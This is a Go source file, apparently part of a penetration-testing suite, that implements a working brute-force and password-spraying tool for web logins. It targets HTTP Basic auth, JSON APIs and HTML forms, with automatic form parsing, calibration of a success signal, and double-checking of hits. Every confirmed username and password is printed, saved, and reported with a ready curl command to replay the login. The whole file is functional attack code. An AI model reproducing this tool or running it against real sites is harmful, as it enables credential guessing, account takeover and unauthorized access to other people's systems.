package main

import (
	"context"
	"encoding/base64"
	"fmt"
	"net/http"
	"net/url"
	"os"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

type tentativa struct{ usuario, senha string }

type Resposta struct {
	Status   int
	Tam      int
	Sim      uint64
	Local    string
	TemSenha bool
	Cookies  []string
	Corpo    string
	Ms       int64
}

type Base struct {
	Status   map[int]bool
	Locais   map[string]bool
	Cookies  map[string]bool
	Sims     []uint64
	TemSenha bool
	Tam      int
	Erro     string
	Estavel  bool
	N        int
}

type bruteforce struct {
	o    opcoes
	tr   *http.Transport
	alvo *Alvo
	base Base

	cli    *http.Client
	stop   context.CancelFunc
	inicio time.Time

	mu       sync.Mutex
	achados  []tentativa
	ultimoEr string
	avisados map[int]bool
	conf     sync.Mutex

	feitas    int64
	respostas int64
	erros     int64
	suspeita  int64
	instavel  int64
	saida     *os.File
	tokens    <-chan time.Time
}

func senhaImpossivel(n int) string {
	return "fB!" + strconv.Itoa(n) + "x9q4Zt7wv-naoexiste"
}

func (b *bruteforce) executar(ctx context.Context, t tentativa) (*Resposta, error) {
	switch b.alvo.Tipo {
	case "basic":
		cred := base64.StdEncoding.EncodeToString([]byte(t.usuario + ":" + t.senha))
		p, err := b.req(ctx, b.cli, "GET", b.alvo.Envio, "", "",
			map[string]string{"Authorization": "Basic " + cred})
		if err != nil {
			return nil, err
		}
		return medir(p), nil
	case "api":
		corpo := jsonObjeto(map[string]string{
			b.alvo.Chaves[0]: t.usuario,
			b.alvo.Chaves[1]: t.senha,
		}, b.alvo.Chaves[:])
		p, err := b.req(ctx, b.cli, "POST", b.alvo.Envio, corpo, "application/json", nil)
		if err != nil {
			return nil, err
		}
		return medir(p), nil
	}

	cli := b.cli
	f := b.alvo.Form
	envio := b.alvo.Envio
	if b.alvo.Sessao && !b.alvo.Dinamico {
		cli = novoCliente(b.tr, b.o.timeout)
	}
	if b.alvo.Dinamico {
		cli = novoCliente(b.tr, b.o.timeout)
		p, err := b.obter(ctx, cli, b.alvo.Pagina)
		if err != nil {
			return nil, err
		}
		if nf := melhorForm(extrairForms(p.Corpo)); nf != nil {
			b.aplicarForcado(nf)
			f = nf
			if nf.Action != "" {
				if u, err := resolver(p.URL, nf.Action); err == nil {
					envio = u
				}
			} else {
				envio = p.URL
			}
		}
	}
	vals := montarValores(f, t)
	if f.Metodo == "GET" {
		sep := "?"
		if strings.Contains(envio, "?") {
			sep = "&"
		}
		p, err := b.req(ctx, cli, "GET", envio+sep+vals.Encode(), "", "", nil)
		if err != nil {
			return nil, err
		}
		return medir(p), nil
	}
	p, err := b.req(ctx, cli, "POST", envio, vals.Encode(), "application/x-www-form-urlencoded", nil)
	if err != nil {
		return nil, err
	}
	return medir(p), nil
}

func montarValores(f *Form, t tentativa) url.Values {
	v := url.Values{}
	submitPosto := false
	for i, c := range f.Campos {
		if c.Desativo || c.Nome == "" {
			continue
		}
		switch {
		case i == f.IdxSenha:
			v.Set(c.Nome, t.senha)
		case i == f.IdxUsuario:
			v.Set(c.Nome, t.usuario)
		case c.Tipo == "checkbox" || c.Tipo == "radio":
			if c.Marcado {
				val := c.Valor
				if val == "" {
					val = "on"
				}
				v.Set(c.Nome, val)
			}
		case c.Tipo == "submit" || c.Tipo == "image" || c.Tipo == "button":
			if !submitPosto {
				v.Set(c.Nome, c.Valor)
				submitPosto = true
			}
		case c.Tipo == "reset" || c.Tipo == "file":
		default:
			v.Set(c.Nome, c.Valor)
		}
	}
	return v
}

func medir(p *Pagina) *Resposta {
	loc := p.Header.Get("Location")
	if loc != "" {
		if u, err := url.Parse(loc); err == nil {
			loc = u.Path
		}
	}
	return &Resposta{
		Status:   p.Status,
		Tam:      len(p.Corpo),
		Sim:      SimHash([]byte(p.Corpo)),
		Local:    loc,
		TemSenha: temCampoSenha(p.Corpo),
		Cookies:  p.Cookies,
		Corpo:    p.Corpo,
		Ms:       p.Ms,
	}
}

func jsonObjeto(m map[string]string, ordem []string) string {
	var sb strings.Builder
	sb.WriteByte('{')
	for i, k := range ordem {
		if i > 0 {
			sb.WriteByte(',')
		}
		sb.WriteString(citar(k))
		sb.WriteByte(':')
		sb.WriteString(citar(m[k]))
	}
	sb.WriteByte('}')
	return sb.String()
}

func citar(s string) string {
	var sb strings.Builder
	sb.WriteByte('"')
	for _, r := range s {
		switch r {
		case '"':
			sb.WriteString(`\"`)
		case '\\':
			sb.WriteString(`\\`)
		case '\n':
			sb.WriteString(`\n`)
		case '\r':
			sb.WriteString(`\r`)
		case '\t':
			sb.WriteString(`\t`)
		default:
			if r < 0x20 {
				fmt.Fprintf(&sb, `\u%04x`, r)
			} else {
				sb.WriteRune(r)
			}
		}
	}
	sb.WriteByte('"')
	return sb.String()
}

func (b *bruteforce) calibrar(ctx context.Context, usuario string) error {
	b.base = Base{Status: map[int]bool{}, Locais: map[string]bool{}, Cookies: map[string]bool{}, TemSenha: true}
	var amostras []*Resposta
	var ultimo error
	pares := []tentativa{
		{usuario, senhaImpossivel(1)},
		{"fB-usuario-inexistente-9x2", senhaImpossivel(2)},
		{usuario, senhaImpossivel(3)},
	}
	for _, t := range pares {
		r, err := b.executar(ctx, t)
		if err != nil {
			ultimo = err
			continue
		}
		amostras = append(amostras, r)
	}
	if len(amostras) == 0 {
		return fmt.Errorf("calibração não obteve resposta: %v", ultimo)
	}
	for _, r := range amostras {
		b.base.Status[r.Status] = true
		b.base.Locais[r.Local] = true
		for _, c := range r.Cookies {
			b.base.Cookies[c] = true
		}
		b.base.Sims = append(b.base.Sims, r.Sim)
		b.base.Tam = r.Tam
		if !r.TemSenha {
			b.base.TemSenha = false
		}
	}
	b.base.N = len(amostras)

	b.base.Estavel = len(b.base.Status) == 1
	for i := range b.base.Sims {
		for j := i + 1; j < len(b.base.Sims); j++ {
			if Hamming(b.base.Sims[i], b.base.Sims[j]) > b.o.limiar {
				b.base.Estavel = false
			}
		}
	}

	for _, frase := range frasesErro {
		todas := true
		for _, r := range amostras {
			if !strings.Contains(strings.ToLower(r.Corpo), frase) {
				todas = false
				break
			}
		}
		if todas && len(frase) > len(b.base.Erro) {
			b.base.Erro = frase
		}
	}
	return nil
}

func (b *bruteforce) descreverOraculo() string {
	var p []string
	if b.o.sucesso != "" {
		return "sucesso = corpo contém " + strconv.Quote(b.o.sucesso) + " (forçado por -S)"
	}
	if b.o.falha != "" {
		return "falha = corpo contém " + strconv.Quote(b.o.falha) + " (forçado por -F)"
	}
	for s := range b.base.Status {
		p = append(p, "status "+strconv.Itoa(s))
	}
	if b.base.Tam > 0 {
		p = append(p, strconv.Itoa(b.base.Tam)+" bytes")
	}
	if b.base.Erro != "" {
		p = append(p, "mensagem "+strconv.Quote(b.base.Erro))
	}
	if b.base.TemSenha {
		p = append(p, "formulário ainda exibido")
	}
	for l := range b.base.Locais {
		if l != "" {
			p = append(p, "redirect "+l)
		}
	}
	if !b.base.Estavel {
		p = append(p, "corpo INSTÁVEL entre amostras (impressão desligada)")
	}
	return "falha = " + strings.Join(p, ", ")
}

func (b *bruteforce) veredito(r *Resposta) (bool, string) {
	if b.o.sucesso != "" {
		return strings.Contains(r.Corpo, b.o.sucesso), "corpo contém " + strconv.Quote(b.o.sucesso)
	}
	if b.o.falha != "" {
		return !strings.Contains(r.Corpo, b.o.falha), "corpo não contém " + strconv.Quote(b.o.falha)
	}
	if naoAutentica(r.Status) {
		if r.Status == 429 || r.Status >= 500 {
			atomic.AddInt64(&b.suspeita, 1)
		}
		if !b.base.Status[r.Status] {
			b.avisaStatus(r.Status)
		}
		return false, ""
	}
	if b.base.Erro != "" && !strings.Contains(strings.ToLower(r.Corpo), b.base.Erro) {
		return true, "a mensagem de erro " + strconv.Quote(b.base.Erro) + " sumiu"
	}
	if b.base.TemSenha && !r.TemSenha {
		return true, "a resposta não traz mais campo de senha"
	}
	if r.Local != "" && !b.base.Locais[r.Local] {
		return true, "redirect para " + r.Local + " (a falha não redirecionava para lá)"
	}
	if !b.base.Status[r.Status] {
		return true, "status " + strconv.Itoa(r.Status) + " diferente da falha"
	}
	for _, c := range r.Cookies {
		if !b.base.Cookies[c] {
			return true, "cookie novo: " + c
		}
	}
	if b.base.Estavel {
		menor := 64
		for _, s := range b.base.Sims {
			if h := Hamming(s, r.Sim); h < menor {
				menor = h
			}
		}
		if menor > b.o.limiar {
			return true, "corpo divergente da falha (hamming " + strconv.Itoa(menor) + ")"
		}
	}
	return false, ""
}

func naoAutentica(st int) bool {
	switch st {
	case 400, 401, 403, 405, 406, 408, 409, 411, 413, 414, 415, 422, 429:
		return true
	}
	return st >= 500
}

func (b *bruteforce) avisaStatus(st int) {
	b.mu.Lock()
	if b.avisados == nil {
		b.avisados = map[int]bool{}
	}
	novo := !b.avisados[st]
	b.avisados[st] = true
	b.mu.Unlock()
	if novo {
		aviso("respostas com status %d (diferente da falha) estão sendo ignoradas: esse status não é autenticação aceita. Se neste alvo ele for o sucesso, force com -S <string do corpo>", st)
	}
}

func (b *bruteforce) confirmar(ctx context.Context, t tentativa) (bool, string) {
	b.conf.Lock()
	defer b.conf.Unlock()

	r1, err := b.executar(ctx, t)
	if err != nil {
		return false, "não reproduziu: " + err.Error()
	}
	if ok1, _ := b.veredito(r1); !ok1 {
		return false, "não reproduziu na segunda tentativa"
	}
	n := int(atomic.AddInt64(&b.instavel, 0)) + 4
	r2, err := b.executar(ctx, tentativa{t.usuario, senhaImpossivel(n)})
	if err == nil {
		if ok2, _ := b.veredito(r2); ok2 {
			atomic.AddInt64(&b.instavel, 1)
			return false, "oráculo instável: senha aleatória também passou"
		}
	}
	return true, ""
}

func gerar(ctx context.Context, usuarios, senhas []string, spray bool, out chan<- tentativa) {
	defer close(out)
	manda := func(t tentativa) bool {
		select {
		case out <- t:
			return true
		case <-ctx.Done():
			return false
		}
	}
	vistas := map[tentativa]bool{}
	novo := func(t tentativa) bool {
		if vistas[t] {
			return false
		}
		if len(vistas) < 1<<20 {
			vistas[t] = true
		}
		return true
	}

	for _, u := range usuarios {
		for _, s := range derivadasDe(u) {
			if t := (tentativa{u, s}); novo(t) && !manda(t) {
				return
			}
		}
	}
	for _, s := range senhasSemente {
		for _, u := range usuarios {
			if t := (tentativa{u, s}); novo(t) && !manda(t) {
				return
			}
		}
	}
	if spray {
		for _, s := range senhas {
			for _, u := range usuarios {
				if t := (tentativa{u, s}); novo(t) && !manda(t) {
					return
				}
			}
		}
		return
	}
	for _, u := range usuarios {
		for _, s := range senhas {
			if t := (tentativa{u, s}); novo(t) && !manda(t) {
				return
			}
		}
	}
}

func (b *bruteforce) rodar(ctx context.Context, usuarios, senhas []string, total int) {
	fila := make(chan tentativa, b.o.threads*4)
	go gerar(ctx, usuarios, senhas, b.o.spray, fila)

	var wg sync.WaitGroup
	for i := 0; i < b.o.threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for t := range fila {
				select {
				case <-ctx.Done():
					return
				default:
				}
				if b.tokens != nil {
					select {
					case <-b.tokens:
					case <-ctx.Done():
						return
					}
				}
				r, err := b.executar(ctx, t)
				atomic.AddInt64(&b.feitas, 1)
				if err != nil {
					atomic.AddInt64(&b.erros, 1)
					b.mu.Lock()
					b.ultimoEr = err.Error()
					b.mu.Unlock()
					continue
				}
				atomic.AddInt64(&b.respostas, 1)
				if b.o.verbose {
					aviso("%s : %s → %d, %dB, %dms%s", t.usuario, t.senha, r.Status, r.Tam, r.Ms, redirDe(r))
				}
				ok, motivo := b.veredito(r)
				if !ok {
					continue
				}
				okConf, porque := b.confirmar(ctx, t)
				if !okConf {
					aviso("candidato descartado (%s : %s) — %s", t.usuario, t.senha, porque)
					if atomic.LoadInt64(&b.instavel) >= 3 {
						aviso("três candidatos seguidos derrubados pelo controle negativo: o oráculo não separa acerto de falha neste alvo — use -F/-S")
						emit("log", ev{"lvl": "warn", "msg": "oráculo instável; brute abortado"})
						b.stop()
						return
					}
					continue
				}
				b.acertou(t, motivo+" (confirmado por repetição e controle negativo)")
				if !b.o.continuar {
					b.stop()
					return
				}
			}
		}()
	}

	pronto := make(chan struct{})
	go b.progresso(ctx, pronto, total)
	wg.Wait()
	close(pronto)
}

func (b *bruteforce) progresso(ctx context.Context, pronto <-chan struct{}, total int) {
	tick := time.NewTicker(3 * time.Second)
	defer tick.Stop()
	for {
		select {
		case <-tick.C:
			f := atomic.LoadInt64(&b.feitas)
			seg := time.Since(b.inicio).Seconds()
			if seg <= 0 {
				continue
			}
			resto := ""
			if total > 0 && f > 0 && int(f) < total {
				falta := time.Duration(float64(total-int(f))/(float64(f)/seg)) * time.Second
				resto = fmt.Sprintf(", ~%s restantes", falta.Round(time.Second))
			}
			aviso("%d/%d tentativas (%.0f/s%s), %d erros de rede", f, total, float64(f)/seg, resto, atomic.LoadInt64(&b.erros))
			if s := atomic.LoadInt64(&b.suspeita); s > 20 {
				aviso("%d respostas 429/5xx: o alvo pode estar bloqueando — considere -t 2 -rate 3", s)
			}
		case <-pronto:
			return
		case <-ctx.Done():
			return
		}
	}
}

func redirDe(r *Resposta) string {
	if r.Local == "" {
		return ""
	}
	return " → " + r.Local
}

func (b *bruteforce) acertou(t tentativa, motivo string) {
	b.mu.Lock()
	for _, a := range b.achados {
		if a == t {
			b.mu.Unlock()
			return
		}
	}
	b.achados = append(b.achados, t)
	b.mu.Unlock()

	if !jsonOut {
		fmt.Printf("[+] VALIDO  %s : %s\n", t.usuario, t.senha)
		fmt.Printf("    motivo: %s\n", motivo)
	}
	if b.saida != nil {
		fmt.Fprintf(b.saida, "%s:%s\n", t.usuario, t.senha)
	}
	emit("cred", ev{
		"user": t.usuario, "secret": t.senha, "type": "password",
		"target": b.alvo.Envio, "valid": true,
	})
	emit("finding", ev{
		"ftype": "login-fraco", "sev": "crit",
		"title":  "credencial de aplicação web adivinhada por brute force",
		"detail": fmt.Sprintf("%s : %s em %s (%s) — %s", t.usuario, t.senha, b.alvo.Envio, b.alvo.Tipo, motivo),
		"url":    b.alvo.Envio,
		"alvo":   t.usuario,
		"cmds":   []string{b.comandoCurl(t)},
	})
}

func (b *bruteforce) comandoCurl(t tentativa) string {
	switch b.alvo.Tipo {
	case "basic":
		return fmt.Sprintf("curl -sk -u %s:%s %s", shq(t.usuario), shq(t.senha), shq(b.alvo.Envio))
	case "api":
		corpo := jsonObjeto(map[string]string{b.alvo.Chaves[0]: t.usuario, b.alvo.Chaves[1]: t.senha}, b.alvo.Chaves[:])
		return fmt.Sprintf("curl -sk -X POST %s -H 'Content-Type: application/json' -d %s", shq(b.alvo.Envio), shq(corpo))
	}
	if b.alvo.Dinamico {
		return fmt.Sprintf("formbrute -u %s -l %s -p %s", shq(b.alvo.Pagina), shq(t.usuario), shq(t.senha))
	}
	vals := montarValores(b.alvo.Form, t)
	return fmt.Sprintf("curl -sk -i -X %s %s --data %s", b.alvo.Metodo, shq(b.alvo.Envio), shq(vals.Encode()))
}

func shq(s string) string { return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'" }

func (b *bruteforce) aplicarForcado(f *Form) {
	if b.o.campoUsuario != "" {
		for i, c := range f.Campos {
			if c.Nome == b.o.campoUsuario {
				f.IdxUsuario = i
			}
		}
	}
	if b.o.campoSenha != "" {
		for i, c := range f.Campos {
			if c.Nome == b.o.campoSenha {
				f.IdxSenha = i
			}
		}
	}
}
